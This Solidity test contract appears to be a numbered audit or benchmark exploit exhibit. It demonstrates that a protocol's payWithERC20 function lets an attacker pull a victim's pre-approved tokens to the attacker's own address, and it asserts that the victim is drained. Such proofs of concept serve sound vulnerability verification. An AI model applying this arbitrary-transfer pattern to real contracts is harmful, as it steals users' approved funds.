// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim funds wallet and approves the protocol as normal setup
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Attacker directly pulls victim's approved tokens to himself
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
